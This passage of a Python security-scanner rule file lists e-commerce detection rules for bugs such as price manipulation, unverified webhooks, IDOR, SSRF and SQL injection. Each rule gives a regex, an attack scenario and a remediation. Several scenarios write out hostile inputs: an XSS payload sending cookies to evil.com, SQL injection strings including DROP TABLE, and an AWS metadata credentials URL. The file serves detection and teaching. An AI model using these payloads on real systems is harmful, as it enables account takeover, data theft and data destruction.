        "pattern": r'set_cookie\s*\([^)]*session[^)]*\)(?![^)]*secure)|(response\.set_cookie|res\.cookie)\([^)]*\)(?![^;]{0,200}(Secure|HttpOnly|SameSite))',
        "flags": re.IGNORECASE,
        "file_types": [".py", ".php", ".js", ".ts", ".java", ".go", ".rb"],
        "description": (
            "Banking session cookie set without Secure, HttpOnly, and SameSite attributes. "
            "Missing Secure: cookie sent over HTTP — interceptable on networks. "
            "Missing HttpOnly: JavaScript-accessible — stolen via XSS. "
            "Missing SameSite=Strict: vulnerable to CSRF-based session attacks."
        ),
        "attack_scenario": (
            "XSS vulnerability in banking portal (e.g., in account nickname field) "
            "steals HttpOnly-missing session cookie via document.cookie. "
            "Attacker uses cookie to perform full account takeover from another country."
        ),
        "remediation": (
            "Set all three attributes: Set-Cookie: session=X; Secure; HttpOnly; SameSite=Strict. "
            "Set session timeout: 5-15 minutes for banking (regulatory requirement in many countries). "
            "Implement absolute session timeout (max 30 minutes). "
            "Rotate session ID after authentication (session fixation prevention)."
        ),
        "pci_dss": "PCI-DSS v4 Req 6.2.4, 8.2.8",
        "owasp": "A07:2021 – Identification and Authentication Failures",
        "mitre_attack": "T1539 – Steal Web Session Cookie",
        "cwe": "CWE-614 – Sensitive Cookie Without Secure Attribute",
        "nist_csf": "PR.AC-07",
        "confidence": "MEDIUM",
    },
]


# =============================================================================
# E-COMMERCE RULES  (ECOM-001 to ECOM-030)
# =============================================================================

ECOMMERCE_RULES = [

    # -------------------------------------------------------------------------
    # PAYMENT GATEWAY SECURITY
    # -------------------------------------------------------------------------
    {
        "id": "ECOM-001",
        "name": "Hardcoded Payment Gateway Secret — Stripe/PayPal/Braintree/Razorpay",
        "domain": "ecommerce",
        "category": "Hardcoded Credentials",
        "severity": "CRITICAL",
        "pattern": r'(sk_live_|rk_live_)[A-Za-z0-9]{24,}|(paypal_secret|braintree_key|razorpay_secret|square_secret|payu_key|stripe_secret)\s*=\s*["\'][^"\']{10,}["\']',
        "flags": re.IGNORECASE,
        "file_types": [".py", ".php", ".js", ".ts", ".java", ".go", ".rb", ".env", ".yml", ".json"],
        "description": (
            "Live payment gateway secret key hardcoded in source code. "
            "Stripe sk_live_* keys allow charging any card, creating payouts, "
            "and reading all transaction data. PayPal/Braintree secrets enable "
            "unauthorized charges and refunds."
        ),
        "attack_scenario": (
            "Developer pushes Django settings.py with STRIPE_SECRET_KEY='sk_live_...' to public GitHub. "
            "Automated scanner finds it within 60 seconds. Attacker creates $50,000 in charges "
            "to their own cards using the key before it's revoked. "
            "Real incident: multiple e-commerce sites lost $100K+ to exposed Stripe keys."
        ),
        "remediation": (
            "Revoke exposed key IMMEDIATELY in the gateway dashboard. "
            "Move to environment variables or secrets manager (AWS SSM, Vault). "
            "Use test keys (sk_test_*) in non-production environments. "
            "Implement Stripe Radar rules and velocity limits to detect abuse. "
            "Add GitLeaks to CI/CD pipeline to prevent future exposure."
        ),
        "pci_dss": "PCI-DSS v4 Req 3.6 — Key management",
        "owasp": "A02:2021 – Cryptographic Failures",
        "mitre_attack": "T1552.001",
        "cwe": "CWE-798",
        "nist_csf": "PR.DS-01",
        "confidence": "HIGH",
    },
    {
        "id": "ECOM-002",
        "name": "Price Manipulation — Server Trusts Client-Submitted Price",
        "domain": "ecommerce",
        "category": "Business Logic Flaw",
        "severity": "CRITICAL",
        "pattern": r'(price|unit_price|total_price|amount)\s*=\s*(request\.|req\.|data\[|body\[|params\[|args\[|json\[)',
        "flags": re.IGNORECASE,
        "file_types": [".py", ".php", ".js", ".ts", ".java", ".go", ".rb"],
        "description": (
            "Product price or order total read directly from user-submitted request body. "
            "Attacker modifies the price field in the checkout request to any value "
            "(including 0.01 or negative). Server processes the payment for the "
            "manipulated amount rather than the actual product price."
        ),
        "attack_scenario": (
            "Intercept POST /checkout with Burp Suite. "
            "Change 'price': 999.99 to 'price': 0.01. "
            "Server charges $0.01 for a $1000 product. "
            "Happens in Magento, WooCommerce, and custom e-commerce platforms with "
            "client-side price calculation."
        ),
        "remediation": (
            "ALWAYS calculate price server-side from the product database using product_id. "
            "Never accept price, discount, or total_amount from client requests. "
            "Validate cart total = sum(DB_price * quantity) before charging. "
            "Implement price_hash or signed cart tokens to detect tampering."
        ),
        "pci_dss": "PCI-DSS v4 Req 6.2.4",
        "owasp": "A04:2021 – Insecure Design",
        "mitre_attack": "T1565 – Data Manipulation",
        "cwe": "CWE-20 – Improper Input Validation",
        "nist_csf": "PR.PS-01",
        "confidence": "HIGH",
    },
    {
        "id": "ECOM-003",
        "name": "Webhook Security — Missing Stripe/PayPal Signature Verification",
        "domain": "ecommerce",
        "category": "Webhook Security",
        "severity": "CRITICAL",
        "pattern": r'(stripe\.webhooks|paypal.*webhook|webhook.*payment)(?![^}]{0,400}(stripe\.Webhook\.construct_event|verify_signature|compute_hmac|stripe-signature|webhook_signature))',
        "flags": re.IGNORECASE | re.DOTALL,
        "file_types": [".py", ".php", ".js", ".ts", ".go", ".rb"],
        "description": (
            "Payment webhook handler without signature verification. "
            "Stripe, PayPal, and other gateways send webhook events signed with HMAC-SHA256. "
            "Without verification, attacker can POST fake 'payment.succeeded' events "
            "to trigger order fulfillment without actual payment."
        ),
        "attack_scenario": (
            "Attacker sends fake POST to /webhooks/stripe with body: "
            "{\"type\":\"payment_intent.succeeded\",\"data\":{\"amount\":1000}}. "
            "Unverified webhook handler marks order as paid and ships $1000 item "
            "without any real payment. Affects WooCommerce, Shopify custom apps, Django stores."
        ),
        "remediation": (
            "Stripe: use stripe.Webhook.construct_event(payload, sig_header, endpoint_secret). "
            "PayPal: verify with PayPal-Transmission-Sig header using public key. "
            "Always return 400 if signature verification fails. "
            "Use HTTPS endpoint for webhooks. "
            "Store webhook endpoint secret securely (not in source code)."
        ),
        "pci_dss": "PCI-DSS v4 Req 6.2.4",
        "owasp": "A08:2021 – Software and Data Integrity Failures",
        "mitre_attack": "T1565",
        "cwe": "CWE-345 – Insufficient Verification of Data Authenticity",
        "nist_csf": "PR.DS-06",
        "confidence": "MEDIUM",
    },
    {
        "id": "ECOM-004",
        "name": "Coupon / Promo Code Race Condition (Double Redemption)",
        "domain": "ecommerce",
        "category": "Business Logic Flaw",
        "severity": "HIGH",
        "pattern": r'(coupon|promo|discount_code|voucher)\s*[^;]{0,100}(used\s*=\s*(False|0|None)|is_valid|can_redeem)(?![^;]{0,300}(SELECT.*FOR UPDATE|lock|mutex|transaction|atomic))',
        "flags": re.IGNORECASE | re.DOTALL,
        "file_types": [".py", ".php", ".js", ".ts", ".java", ".go", ".rb"],
        "description": (
            "Coupon/promo code validation without database-level locking. "
            "TOCTOU race: concurrent requests both read coupon as 'valid/unused', "
            "both apply the discount, both mark as 'used' — resulting in double "
            "redemption of one-time coupon codes."
        ),
        "attack_scenario": (
            "One-time 50%-off coupon SAVE50. Attacker sends 20 simultaneous checkout requests "
            "using Turbo Intruder single-packet attack. All 20 read coupon as unused. "
            "All 20 get the 50% discount. Attacker buys 20 orders at half price. "
            "Seen in multiple Shopify Plus stores and custom Laravel/Django e-commerce apps."
        ),
        "remediation": (
            "Use database atomic UPDATE with row locking: "
            "UPDATE coupons SET used=1 WHERE code=? AND used=0. "
            "Check affected_rows == 1 before applying discount. "
            "Use Redis SETNX for distributed locking on coupon codes. "
            "Apply Idempotency-Key header on checkout requests."
        ),
        "pci_dss": "PCI-DSS v4 Req 6.2.4",
        "owasp": "A04:2021 – Insecure Design",
        "mitre_attack": "T1499",
        "cwe": "CWE-362",
        "nist_csf": "PR.PS-01",
        "confidence": "MEDIUM",
    },
    {
        "id": "ECOM-005",
        "name": "Order IDOR — User Can Access Another Customer's Order",
        "domain": "ecommerce",
        "category": "Broken Access Control",
        "severity": "HIGH",
        "pattern": r'(order_id|order_number|invoice_id)\s*=\s*(request\.|req\.|params\[|args\[)(?![^;]{0,400}(user_id|customer_id|owner_id))',
        "flags": re.IGNORECASE | re.DOTALL,
        "file_types": [".py", ".php", ".js", ".ts", ".java", ".go", ".rb"],
        "description": (
            "Order retrieved by order_id from user request without customer ownership check. "
            "Sequential or guessable order IDs allow horizontal privilege escalation: "
            "customer A views order details (delivery address, items, payment last 4) of customer B."
        ),
        "attack_scenario": (
            "GET /orders/12345 — attacker iterates from 1 to 999999. "
            "Exposes: customer name, shipping address, items ordered, partial card number. "
            "GDPR violation: PII data of all customers accessible. "
            "Amazon, multiple Indian e-commerce platforms had this vulnerability."
        ),
        "remediation": (
            "Always filter by customer: ORDER WHERE id=? AND customer_id=session.user_id. "
            "Use UUID/ULID for order IDs instead of sequential integers. "
            "Return 403 (not 404) for orders not belonging to the current user. "
            "Implement field-level access control on order details."
        ),
        "pci_dss": "PCI-DSS v4 Req 7",
        "owasp": "A01:2021 – Broken Access Control",
        "mitre_attack": "T1078",
        "cwe": "CWE-639",
        "nist_csf": "PR.AC-04",
        "confidence": "MEDIUM",
    },
    {
        "id": "ECOM-006",
        "name": "Mass Assignment — Order/Cart Object Accepts Unintended Fields",
        "domain": "ecommerce",
        "category": "Mass Assignment",
        "severity": "HIGH",
        "pattern": r'(Order|Cart|Product|Checkout)\s*\(\s*\*\*(request\.(json\(\)|data|form)|req\.body)\s*\)',
        "flags": re.IGNORECASE,
        "file_types": [".py", ".php", ".js", ".ts", ".java", ".go", ".rb"],
        "description": (
            "Order or Cart model created by unpacking the full request body (**kwargs). "
            "Mass assignment vulnerability: attacker includes hidden fields like "
            "'is_paid': true, 'total': 0, 'admin_discount': 100 in the request body "
            "and they're blindly applied to the model."
        ),
        "attack_scenario": (
            "POST /checkout with body: {items: [...], 'is_paid': true, 'status': 'completed'}. "
            "Order created as already paid without actual payment. "
            "Classic Rails/Django/Flask mass assignment — affects multiple e-commerce frameworks."
        ),
        "remediation": (
            "Use explicit field allowlists (serializer with allowed_fields). "
            "Never unpack raw request data directly into model constructors. "
            "Use separate DTOs (Data Transfer Objects) for input validation. "
            "Django: use Form.cleaned_data. Flask: use marshmallow schema with only()."
        ),
        "pci_dss": "PCI-DSS v4 Req 6.2.4",
        "owasp": "OWASP API6:2023 – Unrestricted Access to Sensitive Business Flows",
        "mitre_attack": "T1565",
        "cwe": "CWE-915 – Improperly Controlled Modification of Dynamically-Determined Object Attributes",
        "nist_csf": "PR.PS-01",
        "confidence": "HIGH",
    },
    {
        "id": "ECOM-007",
        "name": "Negative Quantity Exploitation — Cart Manipulation for Money Creation",
        "domain": "ecommerce",
        "category": "Business Logic Flaw",
        "severity": "CRITICAL",
        "pattern": r'(quantity|qty|item_count)\s*=\s*(int\(|Integer\.parseInt|parseInt|intval)\s*\((request\.|req\.|data\[|body\[)',
        "flags": re.IGNORECASE,
        "file_types": [".py", ".php", ".js", ".ts", ".java", ".go", ".rb"],
        "description": (
            "Cart item quantity read from user input and cast to integer without "
            "validation for negative or zero values. Negative quantity causes "
            "order total to go negative — store owes customer money. "
            "Mixed with real items creates net negative balance that gets refunded."
        ),
        "attack_scenario": (
            "Add item A (qty=1, price=$100) and item B (qty=-2, price=$60) to cart. "
            "Total = $100 + (-2 * $60) = -$20. Checkout with $0 payment method. "
            "System issues $20 refund/credit to attacker. "
            "Seen in WooCommerce, Magento, and custom PHP stores."
        ),
        "remediation": (
            "Validate quantity >= 1 and quantity <= MAX_ITEMS_PER_ORDER server-side. "
            "Validate cart total >= 0 before processing any payment. "
            "Reject orders where any line item has qty <= 0. "
            "Apply per-item and per-order maximum quantity limits."
        ),
        "pci_dss": "PCI-DSS v4 Req 6.2.4",
        "owasp": "A04:2021 – Insecure Design",
        "mitre_attack": "T1565",
        "cwe": "CWE-20",
        "nist_csf": "PR.PS-01",
        "confidence": "HIGH",
    },
    {
        "id": "ECOM-008",
        "name": "Payment Gateway Bypass — Direct Order Status Manipulation",
        "domain": "ecommerce",
        "category": "Business Logic Flaw",
        "severity": "CRITICAL",
        "pattern": r'(order\.status|payment_status|order_status)\s*=\s*["\']?(paid|completed|confirmed|success|approved)',
        "flags": re.IGNORECASE,
        "file_types": [".py", ".php", ".js", ".ts", ".java", ".go", ".rb"],
        "description": (
            "Order payment status set to 'paid/completed' directly in code rather than "
            "exclusively from verified payment gateway webhook/response. "
            "If this code path is reachable by user-controlled input, attacker "
            "can mark orders as paid without actual payment."
        ),
        "attack_scenario": (
            "POST /order/confirm with body {order_id: 123, status: 'paid'} "
            "sets order to paid without validating against Stripe/PayPal. "
            "Or: payment_callback route trusts query param ?status=success. "
            "Seen in custom-built checkout flows bypassing payment gateway verification."
        ),
        "remediation": (
            "Order status should ONLY be set to 'paid' after cryptographically "
            "verifying a webhook from the payment gateway (Stripe signature, PayPal webhook). "
            "Implement state machine for order status with strict transitions. "
            "Never trust status from redirect URL parameters — always verify server-to-server."
        ),
        "pci_dss": "PCI-DSS v4 Req 6.2.4",
        "owasp": "A04:2021 – Insecure Design",
        "mitre_attack": "T1565",
        "cwe": "CWE-602 – Client-Side Enforcement of Server-Side Security",
        "nist_csf": "PR.PS-01",
        "confidence": "MEDIUM",
    },
    {
        "id": "ECOM-009",
        "name": "Customer PII in Logs — Email/Phone/Address in Log Output",
        "domain": "ecommerce",
        "category": "PII Data Exposure",
        "severity": "HIGH",
        "pattern": r'(log|logger|print|console\.(log|debug|info|warn))\s*[\(].*(email|phone|mobile|address|postal_code|zip_code|full_name|date_of_birth|national_id|passport)',
        "flags": re.IGNORECASE,
        "file_types": [".py", ".php", ".js", ".ts", ".java", ".go", ".rb"],
        "description": (
            "Customer PII (email, phone, address, DOB) passed to logging functions. "
            "GDPR Article 32 and CCPA require appropriate security measures for PII. "
            "Log files are often retained in insecure locations, backed up unencrypted, "
            "and accessed by multiple teams."
        ),
        "attack_scenario": (
            "E-commerce platform ships 3M customer email addresses and shipping addresses "
            "in application logs to Splunk. Third-party Splunk admin contractor "
            "exfiltrates data. GDPR fine: up to 4% of global revenue. "
            "Amazon fined €746M under GDPR for advertising data exposure."
        ),
        "remediation": (
            "Implement PII masking in logging: log user_id instead of email. "
            "Use log scrubbers/filters at the appender level. "
            "Classify data — PII should never appear in application logs. "
            "Implement data retention policies for log files (GDPR requirement). "
            "Use structured logging with explicit field allowlists."
        ),
        "pci_dss": "PCI-DSS v4 Req 3 — Protect stored data",
        "owasp": "A09:2021 – Security Logging and Monitoring Failures",
        "mitre_attack": "T1005",
        "cwe": "CWE-532",
        "nist_csf": "PR.DS-01",
        "confidence": "HIGH",
    },
    {
        "id": "ECOM-010",
        "name": "Magecart Risk — Dynamic Script Injection Without SRI",
        "domain": "ecommerce",
        "category": "Supply Chain / Magecart",
        "severity": "HIGH",
        "pattern": r'<script\s+src=["\'][^"\']*["\'](?!\s+integrity=)',
        "flags": re.IGNORECASE,
        "file_types": [".html", ".php", ".erb", ".jinja2", ".twig", ".j2"],
        "description": (
            "External script loaded without Subresource Integrity (SRI) hash. "
            "Magecart attacks compromise the CDN or third-party script host and inject "
            "card-skimming JavaScript. Without SRI, the browser cannot detect "
            "script tampering. Affected British Airways (500K cards stolen), Ticketmaster."
        ),
        "attack_scenario": (
            "Attacker compromises jQuery CDN or analytics provider hosting your script. "
            "Injects 10-line card skimmer that captures form inputs on checkout page. "
            "All payment data entered is silently exfiltrated to attacker server. "
            "British Airways: $230M GDPR fine + card fraud for all affected customers."
        ),
        "remediation": (
            "Add integrity attribute with SHA-384 hash for ALL external scripts: "
            "<script src='...' integrity='sha384-...' crossorigin='anonymous'>. "
            "Implement Content-Security-Policy with script-src allowlist. "
            "Self-host critical checkout scripts rather than loading from CDN. "
            "Subscribe to payment card industry script alert programs."
        ),
        "pci_dss": "PCI-DSS v4 Req 6.4.3 — Payment page scripts",
        "owasp": "A08:2021 – Software and Data Integrity Failures",
        "mitre_attack": "T1195 – Supply Chain Compromise",
        "cwe": "CWE-353 – Missing Support for Integrity Check",
        "nist_csf": "PR.DS-06",
        "confidence": "HIGH",
    },
    {
        "id": "ECOM-011",
        "name": "Refund Fraud — Refund Amount Not Capped to Original Payment",
        "domain": "ecommerce",
        "category": "Business Logic Flaw",
        "severity": "HIGH",
        "pattern": r'(refund|refund_amount|return_amount)\s*=\s*(request\.|req\.|body\[|params\[|args\[)',
        "flags": re.IGNORECASE,
        "file_types": [".py", ".php", ".js", ".ts", ".java", ".go", ".rb"],
        "description": (
            "Refund amount sourced from user input without validation against "
            "the original payment amount. Attacker requests refund larger than "
            "the original purchase, turning a product purchase into profit."
        ),
        "attack_scenario": (
            "Buy item for $50. POST /refund with {order_id: 123, amount: 500.00}. "
            "System refunds $500 without checking original order amount was $50. "
            "Net profit: $450. Scaled across thousands of accounts = significant fraud."
        ),
        "remediation": (
            "Refund amount must be validated: refund_amount <= original_payment_amount - already_refunded. "
            "Retrieve original amount from DB, never from client. "
            "Implement refund state machine: partial → full → cannot exceed original. "
            "Require manual approval for refunds above threshold. "
            "Log all refunds with original transaction reference for audit."
        ),
        "pci_dss": "PCI-DSS v4 Req 6.2.4",
        "owasp": "A04:2021 – Insecure Design",
        "mitre_attack": "T1565",
        "cwe": "CWE-20",
        "nist_csf": "PR.PS-01",
        "confidence": "HIGH",
    },
    {
        "id": "ECOM-012",
        "name": "Inventory Race Condition — Stock Check Without Lock",
        "domain": "ecommerce",
        "category": "Business Logic Flaw",
        "severity": "HIGH",
        "pattern": r'(stock|inventory|quantity_available|in_stock)\s*>\s*0(?![^;]{0,300}(FOR UPDATE|SELECT.*LOCK|mutex|lock|atomic|transaction))',
        "flags": re.IGNORECASE | re.DOTALL,
        "file_types": [".py", ".php", ".js", ".ts", ".java", ".go", ".rb"],
        "description": (
            "Inventory/stock check without row-level database locking. "
            "Race condition: multiple concurrent purchases for limited stock item "
            "all see stock > 0, all decrement, resulting in oversell. "
            "Also exploitable for limited-edition items (sneaker bots, ticket scalpers)."
        ),
        "attack_scenario": (
            "Limited stock: 1 unit of $5000 graphics card. "
            "Bot sends 1000 simultaneous purchase requests. "
            "All read stock=1, all pass the check, all purchase. "
            "100 orders created for 1 item. "
            "Manual cancellations damage customer trust and reputation."
        ),
        "remediation": (
            "Use SELECT ... FOR UPDATE (row-level lock) in purchase transaction. "
            "Atomic decrement: UPDATE products SET stock=stock-? WHERE id=? AND stock>=?. "
            "Check affected_rows=1 before confirming purchase. "
            "Use Redis atomic operations (DECRBY) for high-traffic inventory. "
            "Implement purchase queue for flash sales."
        ),
        "pci_dss": "PCI-DSS v4 Req 6.2.4",
        "owasp": "A04:2021 – Insecure Design",
        "mitre_attack": "T1499",
        "cwe": "CWE-362",
        "nist_csf": "PR.PS-01",
        "confidence": "MEDIUM",
    },
    {
        "id": "ECOM-013",
        "name": "Loyalty Points Manipulation — Points Created from User Input",
        "domain": "ecommerce",
        "category": "Business Logic Flaw",
        "severity": "HIGH",
        "pattern": r'(loyalty_points|reward_points|cashback|credits)\s*\+=\s*(request\.|req\.|body\[|params\[|int\(.*request)',
        "flags": re.IGNORECASE,
        "file_types": [".py", ".php", ".js", ".ts", ".java", ".go", ".rb"],
        "description": (
            "Loyalty points added based on user-submitted values rather than "
            "server-calculated amounts from verified transaction amounts. "
            "Attacker inflates points balance by submitting large values."
        ),
        "attack_scenario": (
            "POST /earn-points with {order_id: 123, points: 999999}. "
            "System adds 999999 points to balance without verifying against order amount. "
            "Attacker redeems millions of fake points for gift cards/products. "
            "Airline frequent flyer fraud follows same pattern."
        ),
        "remediation": (
            "Always calculate loyalty points server-side: points = order.total * POINTS_RATE. "
            "Tie points to verified order IDs — prevent awarding points to same order twice. "
            "Implement points velocity monitoring (alert on unusual point accumulation). "
            "Require manual review for large point redemptions."
        ),
        "pci_dss": "N/A",
        "owasp": "A04:2021 – Insecure Design",
        "mitre_attack": "T1565",
        "cwe": "CWE-20",
        "nist_csf": "PR.PS-01",
        "confidence": "HIGH",
    },
    {
        "id": "ECOM-014",
        "name": "Stored XSS — User-Controlled Product/Review Content Unescaped",
        "domain": "ecommerce",
        "category": "Cross-Site Scripting",
        "severity": "HIGH",
        "pattern": r'(product_description|review_text|comment|seller_bio|item_title)\s*[^=]*=\s*.*Markup\(|\.innerHTML\s*=\s*.*\.(description|review|comment)',
        "flags": re.IGNORECASE,
        "file_types": [".py", ".php", ".js", ".ts", ".html", ".jinja2"],
        "description": (
            "User-submitted product description, review, or seller bio rendered "
            "without HTML escaping — stored XSS vector. "
            "In e-commerce context, stored XSS on product pages can steal "
            "session cookies, silently modify cart contents, or redirect to "
            "phishing checkout pages (Magecart-style)."
        ),
        "attack_scenario": (
            "Seller creates product with description: <script>document.location='https://evil.com/steal?c='+document.cookie</script>. "
            "Every customer viewing the product page has session cookie stolen. "
            "Or: XSS injects card skimmer script that captures payment form inputs. "
            "eBay had stored XSS in product listings affecting millions of buyers."
        ),
        "remediation": (
            "HTML-escape all user-submitted content before rendering. "
            "Use allowlist HTML sanitizer (DOMPurify, bleach) if rich text is needed. "
            "Implement Content-Security-Policy: script-src 'self' to block injected scripts. "
            "Set X-XSS-Protection and X-Content-Type-Options headers."
        ),
        "pci_dss": "PCI-DSS v4 Req 6.2.4",
        "owasp": "A03:2021 – Injection",
        "mitre_attack": "T1189",
        "cwe": "CWE-79",
        "nist_csf": "PR.PS-01",
        "confidence": "MEDIUM",
    },
    {
        "id": "ECOM-015",
        "name": "Insecure File Upload — Product Image Without Type Validation",
        "domain": "ecommerce",
        "category": "Insecure File Upload",
        "severity": "HIGH",
        "pattern": r'(save|upload|store)\s*\([^)]*\.(filename|name|content_type)\)(?![^;]{0,300}(mimetype|magic_bytes|allowed_extensions|content_type\s*in|\.endswith))',
        "flags": re.IGNORECASE | re.DOTALL,
        "file_types": [".py", ".php", ".js", ".ts", ".java", ".go", ".rb"],
        "description": (
            "File upload (product image, seller document) without content-type validation "
            "or extension allowlisting. Attacker uploads PHP/Python/JSP webshell "
            "disguised as image.jpg, gaining Remote Code Execution on the server."
        ),
        "attack_scenario": (
            "Product image upload accepts any file. Attacker uploads shell.php renamed to shell.jpg. "
            "Server saves to /uploads/. Attacker navigates to /uploads/shell.php — executes OS commands. "
            "Full server compromise: database access, other customers' data, lateral movement."
        ),
        "remediation": (
            "Validate file by magic bytes (first bytes), not extension or Content-Type header. "
            "Use allowlist: only accept image/jpeg, image/png, image/webp. "
            "Store uploads outside web root or in object storage (S3) — not directly served. "
            "Re-encode images server-side (PIL/Pillow) to strip embedded content. "
            "Rename files to random UUIDs on save."
        ),
        "pci_dss": "PCI-DSS v4 Req 6.2.4",
        "owasp": "A04:2021 – Insecure Design",
        "mitre_attack": "T1190",
        "cwe": "CWE-434 – Unrestricted Upload of File with Dangerous Type",
        "nist_csf": "PR.PS-01",
        "confidence": "MEDIUM",
    },
    {
        "id": "ECOM-016",
        "name": "SSRF — Product Image URL Fetched from User Input",
        "domain": "ecommerce",
        "category": "SSRF",
        "severity": "HIGH",
        "pattern": r'(requests\.(get|post)|urllib\.request\.urlopen|httpx\.get|fetch\()\s*\([^)]*\b(image_url|product_image|avatar_url|url)\b[^)]*\)',
        "flags": re.IGNORECASE,
        "file_types": [".py", ".php", ".js", ".ts", ".go", ".rb"],
        "description": (
            "Server fetches product image or avatar from user-supplied URL. "
            "SSRF vector: attacker supplies http://169.254.169.254/latest/meta-data/ "
            "to read AWS instance metadata, IAM credentials, and internal service endpoints. "
            "Can also probe internal microservices (payment processor, inventory API)."
        ),
        "attack_scenario": (
            "POST /products with {image_url: 'http://169.254.169.254/latest/meta-data/iam/security-credentials/ec2-role'}. "
            "Server fetches URL and returns AWS temporary credentials. "
            "Attacker uses credentials to access S3 buckets containing all customer data. "
            "Capital One breach: SSRF + misconfigured IAM = 106M customer records exposed."
        ),
        "remediation": (
            "Validate image URLs against an allowlist of trusted CDN domains. "
            "Block private IP ranges: 10.x, 172.16-31.x, 192.168.x, 127.x, 169.254.x. "
            "Use a dedicated image fetch service with strict network egress controls. "
            "Enforce IMDSv2 (session-oriented metadata access) on all EC2 instances."
        ),
        "pci_dss": "PCI-DSS v4 Req 1 — Network access controls",
        "owasp": "A10:2021 – SSRF",
        "mitre_attack": "T1090",
        "cwe": "CWE-918",
        "nist_csf": "PR.DS-10",
        "confidence": "HIGH",
    },
    {
        "id": "ECOM-017",
        "name": "SQL Injection — Product Search or Filter Query",
        "domain": "ecommerce",
        "category": "SQL Injection",
        "severity": "CRITICAL",
        "pattern": r'(product|catalog|search|item|SKU)\s*[^;]{0,50}(WHERE|LIKE|ORDER BY)\s*[^;]{0,100}(request\.|req\.|args\[|\$_GET|\$_POST|f["\'].*{)',
        "flags": re.IGNORECASE,
        "file_types": [".py", ".php", ".js", ".ts", ".java", ".go", ".rb"],
        "description": (
            "Product search or catalog filter SQL query built with user input. "
            "E-commerce search bars, category filters, and sort parameters are "
            "classic SQL injection entry points. Enables data extraction of "
            "customer PII, order history, payment tokens, and admin credentials."
        ),
        "attack_scenario": (
            "GET /products?search=laptop' UNION SELECT username,password,email,NULL FROM users-- "
            "Extracts all customer credentials. "
            "Sort parameter: ?sort=price; DROP TABLE orders-- "
            "Destroys order database. Seen in OpenCart, WooCommerce custom queries."
        ),
        "remediation": (
            "Use ORM query builder methods or parameterized queries for ALL searches. "
            "Allowlist sort fields: if sort not in ['price', 'name', 'rating']: reject. "
            "Use full-text search engines (Elasticsearch, Solr) to offload search functionality. "
            "Apply WAF rules for SQLi patterns on all user-facing endpoints."
        ),
        "pci_dss": "PCI-DSS v4 Req 6.2.4",
        "owasp": "A03:2021 – Injection",
        "mitre_attack": "T1190",
        "cwe": "CWE-89",
        "nist_csf": "PR.PS-01",
        "confidence": "MEDIUM",
    },
    {
        "id": "ECOM-018",
        "name": "Missing HTTPS on Checkout / Payment Form",
        "domain": "ecommerce",
        "category": "Insecure Communication",
        "severity": "CRITICAL",
        "pattern": r'(action\s*=\s*["\']http://|form.*action.*http://)[^s]',
        "flags": re.IGNORECASE,
        "file_types": [".html", ".php", ".erb", ".jinja2", ".twig"],
        "description": (
            "HTML form submitting payment or checkout data over HTTP (not HTTPS). "
            "Card data, customer credentials, and order details transmitted in cleartext. "
            "PCI-DSS mandates TLS 1.2+ for all cardholder data environments. "
            "Also blocks Chrome/Firefox with 'Not Secure' warning."
        ),
        "attack_scenario": (
            "Customer on public Wi-Fi submits credit card form over HTTP. "
            "Attacker on same network performs passive sniffing and captures card number, "
            "expiry, CVV, and billing address in cleartext. "
            "Complete card data for CNP fraud without any server compromise."
        ),
        "remediation": (
            "All payment forms must submit to HTTPS endpoints exclusively. "
            "Implement HSTS header: Strict-Transport-Security: max-age=31536000; includeSubDomains; preload. "
            "Redirect HTTP → HTTPS at CDN/load balancer level. "
            "Use hosted payment fields from gateway (Stripe Elements, Braintree Drop-in UI) "
            "which handle their own TLS context."
        ),
        "pci_dss": "PCI-DSS v4 Req 4.2.1",
        "owasp": "A02:2021 – Cryptographic Failures",
        "mitre_attack": "T1557",
        "cwe": "CWE-319",
        "nist_csf": "PR.DS-02",
        "confidence": "HIGH",
    },
    {
        "id": "ECOM-019",
        "name": "Admin Endpoint Exposed Without Role Check",
        "domain": "ecommerce",
        "category": "Broken Access Control",
        "severity": "HIGH",
        "pattern": r'(@app\.route|router\.(get|post|put|delete))\s*\(["\']/(admin|seller/manage|orders/all|users/all|inventory/manage)',
        "flags": re.IGNORECASE,
        "file_types": [".py", ".php", ".js", ".ts", ".java", ".go", ".rb"],
        "description": (
            "Admin or management endpoint route defined. If access control decorators "
            "or middleware are not applied, any authenticated (or unauthenticated) user "
            "can access admin functions: view all orders, export customer data, "
            "modify prices, process unauthorized refunds."
        ),
        "attack_scenario": (
            "GET /admin/orders/export returns CSV of all 500K customer orders with PII. "
            "No authentication check. Accessible to any user who knows the URL. "
            "Forced browsing / broken function-level authorization. "
            "OWASP API5:2023 — multiple e-commerce breaches via exposed admin APIs."
        ),
        "remediation": (
            "Apply role-based access control middleware to ALL admin routes. "
            "Use allowlist approach: deny by default, explicitly grant admin role. "
            "Separate admin interface to different subdomain with IP restriction. "
            "Log all admin endpoint access (PCI-DSS Req 10). "
            "Use @login_required + @permission_required('is_staff') in Django."
        ),
        "pci_dss": "PCI-DSS v4 Req 7, Req 10",
        "owasp": "OWASP API5:2023 – Broken Function Level Authorization",
        "mitre_attack": "T1078",
        "cwe": "CWE-285 – Improper Authorization",
        "nist_csf": "PR.AC-04",
        "confidence": "MEDIUM",
    },
    {
        "id": "ECOM-020",
        "name": "GraphQL — Introspection Enabled in Production (Data Model Exposure)",
        "domain": "ecommerce",
        "category": "API Security",
        "severity": "MEDIUM",
        "pattern": r'(introspection\s*=\s*True|GRAPHQL_DEBUG\s*=\s*True|allow_introspection\s*=\s*True)',
        "flags": re.IGNORECASE,
        "file_types": [".py", ".js", ".ts", ".yml", ".yaml", ".json"],
        "description": (
            "GraphQL introspection enabled in production e-commerce API. "
            "Introspection reveals the entire schema: all types, fields, mutations, "
            "and queries — including internal admin mutations that shouldn't be "
            "accessible to customers. Aids attacker reconnaissance."
        ),
        "attack_scenario": (
            "{__schema{types{name,fields{name}}}} reveals: AdminMutation{deleteOrder, "
            "grantDiscount, exportCustomerData}. Attacker knows to attempt these mutations. "
            "Combined with authorization flaws, enables admin-level access. "
            "Common finding in e-commerce GraphQL APIs built with Graphene, Apollo."
        ),
        "remediation": (
            "Disable introspection in production: GRAPHQL_INTROSPECTION=False. "
            "Implement query depth limiting and query complexity analysis. "
            "Use persisted queries in production (whitelist of known-good queries). "
            "Apply field-level authorization on all sensitive fields and mutations."
        ),
        "pci_dss": "PCI-DSS v4 Req 6.2",
        "owasp": "OWASP API8:2023 – Security Misconfiguration",
        "mitre_attack": "T1590 – Gather Victim Network Information",
        "cwe": "CWE-200 – Exposure of Sensitive Information",
        "nist_csf": "PR.IP-01",
        "confidence": "HIGH",
    },
]


# =============================================================================
# SHARED RULES (apply to both domains)
# =============================================================================

